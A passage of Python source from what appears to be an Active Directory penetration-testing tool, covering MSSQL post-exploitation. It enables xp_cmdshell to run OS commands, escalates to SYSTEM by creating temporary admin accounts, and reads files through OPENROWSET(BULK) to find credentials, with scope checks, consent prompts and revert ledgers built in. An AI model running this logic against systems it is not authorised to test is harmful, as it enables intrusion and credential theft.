    directly onto the attack-graph edge status: ``ok`` -> success, an
    ``enable``/auth failure -> attempted, everything else -> failed with
    ``reason``. ``enabled_by_us`` / ``already_enabled`` flow into the edge notes
    so the report and web show whether WE modified the server.
    """

    ok: bool
    enabled_by_us: bool
    already_enabled: bool
    output: str
    reason: str
    execution_identity: str
    # Whether the xp_cmdshell WE enabled was disabled again before returning. When
    # ``enabled_by_us`` is True but ``reverted`` is False, the caller DEFERRED the
    # revert (e.g. to run a follow-up escalation that needs xp_cmdshell to stay
    # on) and MUST revert it later via ``_revert_xp_cmdshell_enable`` using the
    # ``change_id`` / ``original_advanced_on`` / ``linked_server`` below.
    reverted: bool = False
    change_id: str | None = None
    original_advanced_on: bool = False
    linked_server: str | None = None


def _xp_cmdshell_revert_and_confirm(
    backend: ImpacketMSSQLBackend,
    candidate: Any,
    *,
    linked_server: str | None,
    original_advanced_on: bool,
) -> tuple[bool, str | None]:
    """Disable the ``xp_cmdshell`` ADscan enabled, as ``candidate``, then re-read it.

    The SQL transport of the shared revert precedence. Local: restore the
    pre-enable advanced-options state and re-read ``sys.configurations``.
    Linked: disable over the link (``EXEC ... AT``) and re-read the remote
    ``sys.configurations`` through the same link. ``(True, None)`` only when the
    re-read shows ``xp_cmdshell`` off; an unreadable state never confirms.
    """
    from adscan_internal.integrations.mssql import parsers as mssql_parsers  # noqa: PLC0415

    creds = {
        "domain": candidate.domain,
        "username": candidate.username,
        "secret": candidate.secret,
    }
    if linked_server:
        result = backend.execute_query(
            query=mssql_queries.disable_xp_cmdshell_on_link(linked_server),
            timeout=60,
            **creds,
        )
        if not bool(getattr(result, "success", False)):
            return False, str(getattr(result, "error", "") or "the disable over the link failed")
        probe = backend.execute_query(
            query=mssql_queries.xp_cmdshell_state_at_link(linked_server, via_rpc=True),
            timeout=30,
            **creds,
        )
        if not bool(getattr(probe, "success", False)):
            return False, "the re-read over the link failed"
        if mssql_parsers.parse_xp_cmdshell_state(list(probe.rows or [])) is False:
            return True, None
        return False, "the re-read over the link does not show xp_cmdshell disabled"
    result = backend.disable_xp_cmdshell(
        restore_advanced_options=original_advanced_on, timeout=60, **creds
    )
    if not bool(getattr(result, "success", False)):
        return False, str(getattr(result, "error", "") or "the disable was refused")
    post_state, _ = backend._read_xp_cmdshell_state(timeout=30, **creds)
    if post_state == XpCmdshellStatus.DISABLED:
        return True, None
    return False, f"the re-read shows xp_cmdshell {post_state.value}"


def _revert_xp_cmdshell_enable(
    shell: MssqlShell,
    backend: ImpacketMSSQLBackend,
    *,
    domain: str,
    username: str,
    password: str,
    host: str,
    linked_server: str | None,
    change_id: str | None,
    original_advanced_on: bool,
    exclude: tuple[str, ...] = (),
) -> bool:
    """Disable the ``xp_cmdshell`` WE enabled and drive its ledger record to a
    confirmed / manual-required terminal state. Returns True when confirmed.

    ``password`` may be empty when the caller holds only the ledger record (a
    change inherited from a session that ended): the enabling login's secret is
    then looked up in the credential store. ``exclude`` names principals
    already tried for this change.

    THE revert path for every ``xp_cmdshell`` ADscan enabled (the ad-hoc
    post-auth workflow, its linked-server enables and the reusable attack-step
    primitive), through the shared revert precedence: the client cleanup
    account, a verified privileged credential, then the login that enabled it.
    Each attempt is recorded and only a re-read showing the option off settles
    ``reverted_confirmed``; otherwise the record is ``manual_required`` with the
    native command, so the client always gets a cleanup checklist.
    """
    from adscan_internal.services.revert_credentials import (  # noqa: PLC0415
        KIND_CCACHE,
        KIND_NT_HASH,
        KIND_PASSWORD,
        ROLE_CREATOR,
        RevertCandidate,
        run_revert_with_precedence,
    )

    marked = mark_sensitive(linked_server or host, "hostname")
    ledger = _get_env_change_ledger(shell)
    secret_kind = _classify_minted_secret_kind(password)
    # The login that enabled it, exactly as it authenticated (an empty domain is
    # SQL authentication, which a Windows-auth candidate cannot stand in for).
    creator = RevertCandidate(
        role=ROLE_CREATOR,
        username=username,
        domain=domain,
        secret=password,
        kind={"ccache": KIND_CCACHE, "nt_hash": KIND_NT_HASH}.get(secret_kind, KIND_PASSWORD),
    )
    held_in_memory = bool(str(password or "").strip())
    get_change = getattr(ledger, "get_change", None)
    recorded = get_change(change_id) if callable(get_change) and change_id else None
    stored_detail = recorded.get("detail") if isinstance(recorded, dict) else None
    recorded_detail = dict(stored_detail) if isinstance(stored_detail, dict) and stored_detail else {
        "host": host,
        "linked_server": linked_server,
        "original_xp_cmdshell": None if linked_server else False,
        "original_advanced_options": None if linked_server else bool(original_advanced_on),
    }
    from adscan_core.reporting.cleanup_commands import (  # noqa: PLC0415
        mssql_xp_cmdshell_instruction,
    )

    result = run_revert_with_precedence(
        shell,
        ledger=ledger if change_id else None,
        change_id=change_id,
        domain=domain or str(getattr(shell, "domain", "") or ""),
        purpose="mssql_xp_cmdshell_enabled",
        revert_and_confirm=lambda candidate: _xp_cmdshell_revert_and_confirm(
            backend,
            candidate,
            linked_server=linked_server,
            original_advanced_on=original_advanced_on,
        ),
        verification_method=(
            "xp_cmdshell_state_reread_on_link" if linked_server else "xp_cmdshell_state_reread"
        ),
        manual_instructions=mssql_xp_cmdshell_instruction(
            linked_server or host, recorded_detail
        ),
        object_dn=f"{linked_server} (linked server via {host})" if linked_server else host,
        extra_before_creator=[creator] if held_in_memory else [],
        # Without the secret in memory the precedence resolves it from the
        # credential store (an inherited change, undone from its ledger record).
        creator_username="" if held_in_memory else username,
        creator_domain="" if held_in_memory else domain,
        exclude=exclude,
        supported_kinds=(KIND_PASSWORD, KIND_NT_HASH, KIND_CCACHE),
        description="xp_cmdshell disable",
    )
    if result.confirmed:
        print_info_debug(f"xp_cmdshell reverted to disabled on {marked}.")
        return True
    print_warning(
        f"xp_cmdshell revert was NOT confirmed on {marked}. Verify the SQL "
        "Server configuration manually."
    )
    return False


def _finalize_xp_cmdshell_result(
    result: XpCmdshellExecResult,
    *,
    shell: MssqlShell,
    backend: ImpacketMSSQLBackend,
    domain: str,
    username: str,
    password: str,
    host: str,
    linked_server: str | None,
    change_id: str | None,
    original_advanced_on: bool,
    revert: bool,
) -> XpCmdshellExecResult:
    """Revert the xp_cmdshell WE enabled (unless deferred) + stamp the tracking
    fields on the result.

    Reverting REGARDLESS of the command outcome is the invariant that stops a
    best-effort execution from leaving the client's SQL Server configuration
    modified. When ``revert=False`` the caller keeps xp_cmdshell on for a
    follow-up (e.g. a SYSTEM escalation) and MUST revert it later via the returned
    ``change_id`` / ``linked_server`` / ``original_advanced_on``.
    """
    reverted = False
    if result.enabled_by_us and change_id and revert:
        reverted = _revert_xp_cmdshell_enable(
            shell,
            backend,
            domain=domain,
            username=username,
            password=password,
            host=host,
            linked_server=linked_server,
            change_id=change_id,
            original_advanced_on=original_advanced_on,
        )
    return replace(
        result,
        reverted=reverted,
        change_id=change_id,
        original_advanced_on=original_advanced_on,
        linked_server=linked_server,
    )


def execute_xp_cmdshell_on_instance(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    linked_server: str | None = None,
    command: str = "whoami",
    already_enabled_hint: bool | None = None,
    revert: bool = True,
) -> XpCmdshellExecResult:
    """Enable-if-needed + run ONE ``xp_cmdshell`` command on an instance (SSOT).

    The single reusable primitive for the ``XpCmdshell`` attack-step: it does the
    smallest cohesive unit both callers share — build the backend exactly like
    :func:`run_mssql_postauth_workflow` (posture-aware NTLM sticky fallback +
    DC/KDC resolution), check the current ``xp_cmdshell`` state, consent + enable
    + ledger-register when disabled (via the shared
    :func:`_ensure_xp_cmdshell_enabled_local` /
    :func:`_ensure_xp_cmdshell_enabled_linked` helpers, so the scan-end ledger
    path reverts what WE enabled), verify usability for the local path, run the
    command, and return an :class:`XpCmdshellExecResult`. It does NOT re-verify
    the SQL access already proven by the earlier ``SQLAccess`` / ``SQLAdmin``
    step, and does NOT revert (the ledger record tracks that).

    Args:
        shell: The MSSQL shell (threaded for consent / non-interactive default
            and to resolve the ledger + posture).
        domain: Authentication domain for the credential.
        host: The SOURCE MSSQL instance host to connect to.
        username: Login / sAMAccountName for the connection.
        password: Password, NT hash, or ``.ccache`` path.
        linked_server: When set, execute ``AT [linked_server]`` (the command runs
            on the linked instance reached via ``host``); ``None`` runs locally.
        command: The OS command to run (default a benign ``whoami`` identity probe).
        already_enabled_hint: Pre-observed ``xp_cmdshell`` state from an earlier
            step (skips the state re-read when provided).

    Returns:
        An :class:`XpCmdshellExecResult` mapping onto the attack-graph edge status.
    """
    from adscan_internal.models.domain import resolve_dc_ip
    from adscan_internal.services.mssql_auth import (
        resolve_mssql_ntlm_fallback_secret,
    )

    marked_host = mark_sensitive(host, "hostname")
    marked_user = mark_sensitive(username, "user")
    is_linked = bool(linked_server)

    # Build the backend the SAME way the monolith does (SSOT): Kerberos-first with
    # a posture-aware sticky NTLM fallback and an explicit DC/KDC IP.
    kdc_host = resolve_dc_ip(
        (getattr(shell, "domains_data", None) or {}).get(domain) or {}
    )
    ntlm_fallback_secret = resolve_mssql_ntlm_fallback_secret(
        shell,
        domain=domain,
        username=username,
        wire_secret=password,
        password=password,
    )
    # Multi-homed split: connect to the reachable IP (impacket TDS resolves the
    # name itself and takes only getaddrinfo()[0], dead-ending on an unreachable
    # NIC), keep the FQDN as the Kerberos SPN. See CLAUDE.md "Resolving a host to
    # its reachable IP".
    from adscan_internal.services.host_address_resolver import (  # noqa: PLC0415
        resolve_connect_and_spn,
    )

    connect_host, spn_host = resolve_connect_and_spn(
        shell, host=host, domain=domain, resolver_ip=kdc_host, service="mssql", probe_port=1433
    )
    backend = ImpacketMSSQLBackend(
        host=connect_host,
        domain=domain,
        kerberos_target_hostname=spn_host,
        kdc_host=kdc_host,
        ntlm_fallback_secret=ntlm_fallback_secret,
    )

    # A command sent AT [link] runs on the linked host: nothing is sent when
    # that host is outside the engagement scope (engagement-scope SSOT).
    if is_linked and _refuse_linked_server_outside_scope(
        shell,
        backend,
        domain=domain,
        linked_server=linked_server,  # type: ignore[arg-type]
        username=username,
        secret=password,
        action="xp_cmdshell through a linked server",
    ):
        return XpCmdshellExecResult(
            ok=False,
            enabled_by_us=False,
            already_enabled=False,
            output="",
            reason=NOT_EXECUTED_OUTSIDE_SCOPE,
            execution_identity="",
            linked_server=linked_server,
        )

    # Observe the current xp_cmdshell state before touching anything.
    if is_linked:
        # A linked server's remote state cannot be read cheaply from here; treat
        # the hint (if any) as the observation and otherwise attempt the enable.
        already_enabled = bool(already_enabled_hint) if already_enabled_hint is not None else False
    elif already_enabled_hint is not None:
        already_enabled = bool(already_enabled_hint)
    else:
        try:
            _state, _ = backend._read_xp_cmdshell_state(
                domain=domain,
                username=username,
                secret=password,
                timeout=30,
            )
            already_enabled = _state == XpCmdshellStatus.ENABLED
        except Exception as exc:  # noqa: BLE001 - state read is best-effort
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            already_enabled = False

    enabled_by_us = False
    change_id: str | None = None
    original_advanced_on = False
    if is_linked:
        linked_outcome = _ensure_xp_cmdshell_enabled_linked(
            shell,
            backend,
            domain=domain,
            host=host,
            linked_server=linked_server,  # type: ignore[arg-type]
            username=username,
            secret=password,
        )
        if linked_outcome.outside_scope:
            return XpCmdshellExecResult(
                ok=False,
                enabled_by_us=False,
                already_enabled=already_enabled,
                output="",
                reason=NOT_EXECUTED_OUTSIDE_SCOPE,
                execution_identity="",
                linked_server=linked_server,
            )
        if linked_outcome.declined:
            return XpCmdshellExecResult(
                ok=False,
                enabled_by_us=False,
                already_enabled=already_enabled,
                output="",
                reason="operator_declined_enable",
                execution_identity="",
            )
        if not linked_outcome.enabled:
            return XpCmdshellExecResult(
                ok=False,
                enabled_by_us=False,
                already_enabled=already_enabled,
                output="",
                reason="xp_cmdshell_enable_failed",
                execution_identity="",
            )
        enabled_by_us = True
        change_id = linked_outcome.change_id
    else:
        local_outcome = _ensure_xp_cmdshell_enabled_local(
            shell,
            backend,
            domain=domain,
            host=host,
            username=username,
            secret=password,
            marked_host=marked_host,
            marked_user=marked_user,
            currently_enabled=already_enabled,
        )
        if local_outcome.declined:
            return XpCmdshellExecResult(
                ok=False,
                enabled_by_us=False,
                already_enabled=already_enabled,
                output="",
                reason="operator_declined_enable",
                execution_identity="",
            )
        if not local_outcome.xp_enabled:
            return XpCmdshellExecResult(
                ok=False,
                enabled_by_us=False,
                already_enabled=already_enabled,
                output="",
                reason="xp_cmdshell_not_enabled",
                execution_identity="",
            )
        enabled_by_us = local_outcome.enabled_by_us
        change_id = local_outcome.local_change_id
        original_advanced_on = local_outcome.original_advanced_on
        # Enabled != usable: a non-sysadmin login can still be denied EXECUTE or
        # miss a proxy account. Confirm with the existing benign probe (SSOT).
        if not _verify_xp_cmdshell_executable(
            backend,
            domain=domain,
            username=username,
            secret=password,
        ):
            # We enabled it but it is not usable — still route through finalize so
            # the enable WE made is reverted, never left on the client's server.
            return _finalize_xp_cmdshell_result(
                XpCmdshellExecResult(
                    ok=False,
                    enabled_by_us=enabled_by_us,
                    already_enabled=already_enabled,
                    output="",
                    reason="xp_cmdshell_not_usable",
                    execution_identity="",
                ),
                shell=shell,
                backend=backend,
                domain=domain,
                username=username,
                password=password,
                host=host,
                linked_server=linked_server,
                change_id=change_id,
                original_advanced_on=original_advanced_on,
                revert=revert,
            )

    # Run the requested command (local, or AT [linked_server]).
    try:
        exec_result = backend.execute_command(
            domain=domain,
            username=username,
            secret=password,
            command=command,
            host=host,
            linked_server=linked_server,
            timeout=120,
        )
    except Exception as exc:  # noqa: BLE001 - surface as a failed step, not a crash
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        result = XpCmdshellExecResult(
            ok=False,
            enabled_by_us=enabled_by_us,
            already_enabled=already_enabled,
            output="",
            reason=f"execution_error: {exc}",
            execution_identity="",
        )
    else:
        output = exec_result.stdout or ""
        lines = exec_result.stdout_lines
        identity = lines[0].strip() if lines else ""
        if not exec_result.success:
            result = XpCmdshellExecResult(
                ok=False,
                enabled_by_us=enabled_by_us,
                already_enabled=already_enabled,
                output=output,
                reason=str(exec_result.error_message or "command_execution_failed"),
                execution_identity=identity,
            )
        else:
            result = XpCmdshellExecResult(
                ok=True,
                enabled_by_us=enabled_by_us,
                already_enabled=already_enabled,
                output=output,
                reason="",
                execution_identity=identity,
            )

    # Revert what WE enabled (unless deferred) regardless of command outcome.
    return _finalize_xp_cmdshell_result(
        result,
        shell=shell,
        backend=backend,
        domain=domain,
        username=username,
        password=password,
        host=host,
        linked_server=linked_server,
        change_id=change_id,
        original_advanced_on=original_advanced_on,
        revert=revert,
    )


def _consent_mssql_system_escalation(shell: MssqlShell, *, target: str) -> bool:
    """Consent gate for the post-XpCmdshell SYSTEM-escalation follow-up.

    Escalating the confirmed ``xp_cmdshell`` RCE to ``NT AUTHORITY\\SYSTEM`` mints
    a temporary local/domain admin account on the client's host (auto-removed
    afterward). ``ADSCAN_NO_MSSQL_ESCALATION=1`` opts out entirely (returns
    ``False``). Non-interactive engagements proceed by default — the money-path
    convention for post-exploitation: the attack path was already selected.
    Interactive runs must confirm explicitly (default ``No`` — this is destructive).

    Args:
        shell: The MSSQL shell (threaded so the non-interactive predicate can see
            ``shell.auto`` / the session command type).
        target: Human-readable escalation target label (the ``to_label`` or host).

    Returns:
        True to proceed with the escalation, False to skip it.
    """
    if os.environ.get("ADSCAN_NO_MSSQL_ESCALATION") == "1":
        print_info_debug(
            "ADSCAN_NO_MSSQL_ESCALATION=1 — skipping the MSSQL SYSTEM escalation "
            "follow-up."
        )
        return False
    if is_non_interactive(shell):
        print_info_debug(
            "Non-interactive engagement — proceeding with the MSSQL SYSTEM "
            f"escalation follow-up against {mark_sensitive(target, 'hostname')}."
        )
        return True

    from adscan_core.output import confirm_operation  # noqa: PLC0415

    return _prompt_events.ask_as("mssql.consent_mssql_system_escalation", confirm_operation)(
        "MSSQL SYSTEM Escalation",
        "Escalate the confirmed xp_cmdshell RCE to NT AUTHORITY\\SYSTEM and mint a "
        "temporary admin account (auto-removed afterward) to prove domain impact.",
        context={"Target": target},
        default=False,
        icon="⚡",
    )


def _resolve_cross_domain_target_domain(
    shell: MssqlShell, *, auth_domain: str, target_host: str
) -> str:
    """Return the AD domain that actually owns ``target_host`` for credential handoff.

    A linked-server escalation target is usually inside the same domain as the
    source MSSQL instance (``auth_domain``). It is NOT always — the classic
    cross-forest chain is an untrusted-but-linked SQL Server pointing at a DC in
    a completely different realm (e.g. ``darkzero.htb`` DC01 -> ``darkzero.ext``
    DC02). A credential minted on that host belongs to the FOREIGN domain, never
    ``auth_domain``; feeding ``auth_domain`` into ``add_credential`` sends the
    verification AS-REQ to the wrong KDC and the credential can never resolve.

    Resolution: derive the candidate domain from ``target_host``'s FQDN suffix
    and only trust it when ``domains_data`` already has a REAL entry for that
    domain — populated by trust enumeration's cross-domain connectivity precheck
    (``domains.py`` / ``domain_connectivity_service.py``), never invented here.
    When no such entry exists (the common same-domain case, or an FQDN-less
    short host label), this returns ``auth_domain`` unchanged so every existing
    same-domain caller is byte-for-byte unaffected.
    """
    host = str(target_host or "").strip().rstrip(".").lower()
    auth_domain_clean = str(auth_domain or "").strip().rstrip(".").lower()
    if "." not in host:
        return auth_domain
    suffix = host.split(".", 1)[1].strip(".")
    if not suffix or suffix == auth_domain_clean:
        return auth_domain
    domains_data = getattr(shell, "domains_data", None) or {}
    for candidate_domain in domains_data:
        if str(candidate_domain or "").strip().rstrip(".").lower() == suffix:
            return str(candidate_domain)
    return auth_domain


def _resolve_linked_escalation_target(
    shell: MssqlShell,
    *,
    domain: str,
    to_label: str,
    linked_server: str | None,
) -> tuple[str, str, str, bool, str]:
    """Resolve the SYSTEM-escalation target (host, IP, FQDN, is_dc, target_domain).

    The ``XpCmdshell`` edge terminates at ``to_label`` — the linked-server remote
    instance (e.g. ``DC02`` in a ``DC01 -> DC02`` chain) or the local instance
    itself. This resolves that graph-node label into a connectable host string and
    reuses the Domain-Controller detection from :func:`run_mssql_takeover`: when
    the escalation target IS a DC, the minted account is a DOMAIN account added to
    the domain's BUILTIN\\Administrators (``is_dc=True``), otherwise a local Administrator.

    ``is_dc`` is checked against the escalation TARGET's own domain's DC
    topology, not the auth domain's — resolved via ``target_domain`` (see
    :func:`_resolve_cross_domain_target_domain`, computed first so this check can
    consume it). In a same-domain escalation ``target_domain == domain`` and this
    is unchanged; in a cross-forest linked-server chain (auth domain
    ``darkzero.htb`` escalating a linked target that is a DC of ``darkzero.ext``)
    the auth domain's DC records never match the foreign DC's FQDN/IP, so an
    auth-domain-scoped check always resolves ``is_dc=False`` — silently routing a
    genuine Domain Controller through the local-Administrators branch instead of
    the domain's Administrators (S-1-5-32-544). Uses :func:`resolve_domain_controllers`, the
    alias-aware DC-topology SSOT (IP<->FQDN<->short-name), rather than a private
    string comparison. ``net user``/``net group`` still run through the
    LINKED-SERVER chain authenticated with the auth-domain credential (unchanged
    connection semantics) — only the "is this target a DC, and which domain's DC
    topology proves it" question is now scoped correctly. The DC-branch
    verification (native LDAP RID-512 check) is likewise scoped to
    ``target_domain``, not the connection ``domain`` — see
    :class:`MssqlSeImpersonateService`'s ``verification_domain``.

    Args:
        shell: The MSSQL shell (used to load the attack graph + domains data).
        domain: The (authentication) domain whose graph/DC data to consult.
        to_label: The XpCmdshell edge's target node label.
        linked_server: The linked-server name when the RCE ran ``AT [link]``.

    Returns:
        ``(target_host, target_ip, target_fqdn, is_dc, target_domain)``.
        ``target_ip`` is always non-empty (falls back to the resolved host
        string) so the derived edge can be recorded.
    """
    from adscan_internal.models.domain import (  # noqa: PLC0415
        resolve_dc_fqdn,
        resolve_dc_ip,
        resolve_domain_controllers,
    )
    from adscan_internal.services.attack_graph_service import (  # noqa: PLC0415
        resolve_netexec_target_for_node_label,
    )

    label = str(to_label or linked_server or "").strip()
    domain_record = (getattr(shell, "domains_data", None) or {}).get(domain) or {}
    dc_fqdn = str(resolve_dc_fqdn(domain_record, target_domain=domain) or "").lower()
    kdc_host = resolve_dc_ip(domain_record)

    resolved_host: str | None = None
    try:
        resolved_host = resolve_netexec_target_for_node_label(
            shell, domain, node_label=label
        )
    except Exception as exc:  # noqa: BLE001 - resolution is best-effort
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
    target_host = str(resolved_host or label or "").strip()

    # Resolve target_domain FIRST — is_dc must be checked against ITS DC
    # topology, not the auth domain's (see docstring: the cross-forest bug).
    target_domain = _resolve_cross_domain_target_domain(
        shell, auth_domain=domain, target_host=target_host
    )
    target_domain_record = (
        (getattr(shell, "domains_data", None) or {}).get(target_domain) or {}
    )
    if target_domain != domain and target_domain_record:
        target_dc_topology = resolve_domain_controllers(target_domain_record)
        is_dc = bool(target_host) and (
            target_dc_topology.is_sole_dc(target_host) is not None
        )
        target_dc_fqdn = str(
            resolve_dc_fqdn(target_domain_record, target_domain=target_domain) or ""
        ).lower()
        target_kdc_host = resolve_dc_ip(target_domain_record)
    else:
        # Same-domain escalation (the common case): unchanged behaviour, scoped
        # to the auth domain's own DC record.
        host_l = target_host.lower()
        is_dc = bool(host_l) and (
            host_l == dc_fqdn
            or (bool(kdc_host) and host_l == str(kdc_host).lower())
            or (bool(dc_fqdn) and host_l.split(".", 1)[0] == dc_fqdn.split(".", 1)[0])
        )
        target_dc_fqdn = dc_fqdn
        target_kdc_host = kdc_host

    if is_dc:
        target_fqdn = target_dc_fqdn or target_host
        target_ip = str(target_kdc_host or target_host)
    else:
        target_fqdn = target_host if "." in target_host else ""
        target_ip = target_host
    return target_host, target_ip, target_fqdn, is_dc, target_domain


def revert_deferred_xp_cmdshell(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    xp_result: XpCmdshellExecResult,
) -> None:
    """Disable a DEFERRED ``xp_cmdshell`` enable exactly once (best-effort).

    :func:`execute_xp_cmdshell_on_instance` called with ``revert=False`` keeps
    ``xp_cmdshell`` on so a follow-up escalation can use it, returning the
    ``change_id`` / ``original_advanced_on`` / ``linked_server`` needed to revert
    later. This is the single deferred-revert entry point: it no-ops when WE did
    not enable it, when there is no tracked change, or when it was already
    reverted, then rebuilds the backend and delegates to the shared
    :func:`_revert_xp_cmdshell_enable` so an ``xp_cmdshell`` we turned on is always
    turned back off — never leaving the client's SQL Server modified.

    Idempotent: it stamps ``xp_result.reverted`` so a second call (e.g. the
    handler's defensive fallback) is a no-op.
    """
    try:
        if (
            not (xp_result.enabled_by_us and xp_result.change_id)
            or xp_result.reverted
        ):
            return
        # Mark reverted up front so any re-entrant / fallback call no-ops.
        xp_result.reverted = True

        from adscan_internal.models.domain import resolve_dc_ip  # noqa: PLC0415

        kdc_host = resolve_dc_ip(
            (getattr(shell, "domains_data", None) or {}).get(domain) or {}
        )
        # Multi-homed split: reachable IP for the connect, FQDN for the SPN.
        from adscan_internal.services.host_address_resolver import (  # noqa: PLC0415
            resolve_connect_and_spn,
        )

        connect_host, spn_host = resolve_connect_and_spn(
            shell, host=host, domain=domain, resolver_ip=kdc_host, service="mssql", probe_port=1433
        )
        backend = ImpacketMSSQLBackend(
            host=connect_host,
            domain=domain,
            kerberos_target_hostname=spn_host,
            kdc_host=kdc_host,
        )
        _revert_xp_cmdshell_enable(
            shell,
            backend,
            domain=domain,
            username=username,
            password=password,
            host=host,
            linked_server=xp_result.linked_server,
            change_id=xp_result.change_id,
            original_advanced_on=xp_result.original_advanced_on,
        )
    except Exception as exc:  # noqa: BLE001 - deferred revert is best-effort hygiene
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_warning(f"Deferred xp_cmdshell revert raised: {exc}.")


def revert_ledger_xp_cmdshell_entry(
    shell: MssqlShell,
    *,
    ledger: Any,
    entry: dict[str, Any],
    exclude: tuple[str, ...] = (),
) -> bool:
    """Undo an ``xp_cmdshell`` enable from its LEDGER RECORD alone.

    The dispatcher the final revert pass uses for ``mssql_xp_cmdshell_enabled``.
    A run that ended (killed, crashed) loses the in-memory handle
    :func:`revert_deferred_xp_cmdshell` needs, and the record it left behind is
    all the next run of the workspace holds. Everything the revert needs is on
    that record: the instance, the linked server, the values both settings had
    before the change and the login that made it. The undo goes through the
    same revert precedence as a change of this run (cleanup account first), and
    only a re-read showing the option off settles ``reverted_confirmed``.

    A record whose ``original_xp_cmdshell`` is true was already on before the
    assessment: it is not ADscan's change, so nothing is disabled.

    Returns:
        True when the revert was confirmed by a re-read.
    """
    detail = entry.get("detail") if isinstance(entry.get("detail"), dict) else {}
    detail = dict(detail or {})
    change_id = str(entry.get("change_id") or "").strip() or None
    linked_server = str(detail.get("linked_server") or "").strip() or None
    host = str(detail.get("host") or "").strip()
    if not host and not linked_server:
        host = str(entry.get("target") or "").strip()
    domain = str(entry.get("domain") or detail.get("executor_domain") or "").strip()
    if not host or not change_id or detail.get("original_xp_cmdshell") is True:
        return False

    from adscan_internal.models.domain import resolve_dc_ip  # noqa: PLC0415
    from adscan_internal.services.host_address_resolver import (  # noqa: PLC0415
        resolve_connect_and_spn,
    )

    kdc_host = resolve_dc_ip((getattr(shell, "domains_data", None) or {}).get(domain) or {})
    connect_host, spn_host = resolve_connect_and_spn(
        shell, host=host, domain=domain, resolver_ip=kdc_host, service="mssql", probe_port=1433
    )
    backend = ImpacketMSSQLBackend(
        host=connect_host,
        domain=domain,
        kerberos_target_hostname=spn_host,
        kdc_host=kdc_host,
    )
    return _revert_xp_cmdshell_enable(
        shell,
        backend,
        domain=str(detail.get("executor_domain") or domain),
        username=str(detail.get("executor_username") or "").strip(),
        password="",
        host=host,
        linked_server=linked_server,
        change_id=change_id,
        # Unknown restores the product default, as the in-session revert does;
        # the manual instruction never assumes it.
        original_advanced_on=bool(detail.get("original_advanced_options")),
        exclude=tuple(exclude),
    )


@dataclass(frozen=True, slots=True)
class OpenRowsetBulkReadResult:
    """Outcome of one ``OPENROWSET(BULK ...)`` content-read attack-step execution."""

    ok: bool
    reason: str = ""
    entry_count: int = 0
    output_path: str | None = None
    phases_run: tuple[dict[str, object], ...] = ()


def run_openrowset_bulk_read_on_instance(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    linked_server: str | None = None,
) -> OpenRowsetBulkReadResult:
    """Confirm ADMINISTER BULK OPERATIONS live, discover files via ``xp_dirtree``,
    read their content via ``OPENROWSET(BULK ..., SINGLE_BLOB)``, and feed the
    bytes into the EXISTING credential-hygiene analysis pipeline — the
    executable form of the ``MssqlOpenRowsetBulkRead`` attack step (chained off
    SQLAccess / SQLAdmin / MssqlLinkedServerLateral, mirroring
    :func:`execute_xp_cmdshell_on_instance`).

    Unlike ``xp_cmdshell`` this needs no enable/revert dance — the capability
    either exists (sysadmin, ``bulkadmin`` role membership, or an explicit
    ``ADMINISTER BULK OPERATIONS`` grant) or it does not; there is no
    configuration state to flip.

    Reuses the SAME discovery + manifest shape as the low-privilege
    ``xp_dirtree`` review (``mssql_xp_dirtree_review_service``) and the SAME
    sensitive-phase execution pipeline (``WindowsSensitivePhaseExecutionService``
    / ``WindowsArtifactAcquisitionService``) so the secret review / loot-credential
    analysis is unchanged regardless of which transport discovered the files.
    """
    from adscan_internal.models.domain import resolve_dc_ip
    from adscan_internal.services.mssql_auth import (
        resolve_mssql_ntlm_fallback_secret,
    )
    from adscan_internal.services.mssql_xp_dirtree_review_service import (
        DEFAULT_XP_DIRTREE_REVIEW_ROOTS,
        DEFAULT_XP_DIRTREE_WALK_DEPTH,
        build_manifest_from_xp_dirtree_walk,
    )

    marked_host = mark_sensitive(host, "hostname")
    _link_label = f" AT [{mark_sensitive(linked_server, 'hostname')}]" if linked_server else ""

    kdc_host = resolve_dc_ip(
        (getattr(shell, "domains_data", None) or {}).get(domain) or {}
    )
    ntlm_fallback_secret = resolve_mssql_ntlm_fallback_secret(
        shell,
        domain=domain,
        username=username,
        wire_secret=password,
        password=password,
    )
    # Multi-homed split: reachable IP for the connect, FQDN for the SPN.
    from adscan_internal.services.host_address_resolver import (  # noqa: PLC0415
        resolve_connect_and_spn,
    )

    connect_host, spn_host = resolve_connect_and_spn(
        shell, host=host, domain=domain, resolver_ip=kdc_host, service="mssql", probe_port=1433
    )
    backend = ImpacketMSSQLBackend(
        host=connect_host,
        domain=domain,
        kerberos_target_hostname=spn_host,
        kdc_host=kdc_host,
        ntlm_fallback_secret=ntlm_fallback_secret,
    )

    if linked_server and _refuse_linked_server_outside_scope(
        shell,
        backend,
        domain=domain,
        linked_server=linked_server,
        username=username,
        secret=password,
        action="OPENROWSET bulk read through a linked server",
    ):
        return OpenRowsetBulkReadResult(ok=False, reason=NOT_EXECUTED_OUTSIDE_SCOPE)

    # Live-confirm the capability — the graph fact may be stale, and a
    # below-sysadmin SQLAccess login's ADMINISTER BULK OPERATIONS grant can be
    # revoked between collection and execution.
    capability_result = backend.execute_query(
        domain=domain,
        username=username,
        secret=password,
        query=mssql_queries.BULK_OPERATIONS_CAPABILITY_PROBE,
        linked_server=linked_server,
        timeout=30,
    )
    if not capability_result.success:
        return OpenRowsetBulkReadResult(ok=False, reason="capability_probe_failed")
    bulk_capable = False
    for row in capability_result.rows or []:
        value = row.get("bulk_admin")
        if value is None:
            continue
        bulk_capable = bool(value) if isinstance(value, bool) else bool(int(value))
        break
    if not bulk_capable:
        print_info(
            f"OPENROWSET(BULK ...) is not reachable on {marked_host}{_link_label}: "
            "the connecting login does not hold ADMINISTER BULK OPERATIONS."
        )
        return OpenRowsetBulkReadResult(ok=False, reason="not_bulk_capable")

    # Discovery — SAME default review roots + manifest shape the low-privilege
    # xp_dirtree review builds (queried directly via execute_query so the
    # linked-server case is supported; the review service's own wrapper method
    # has no linked_server parameter).
    rows_by_root: dict[str, list[dict]] = {}
    for root in DEFAULT_XP_DIRTREE_REVIEW_ROOTS:
        discovery_result = backend.execute_query(
            domain=domain,
            username=username,
            secret=password,
            query=mssql_queries.xp_dirtree_local(
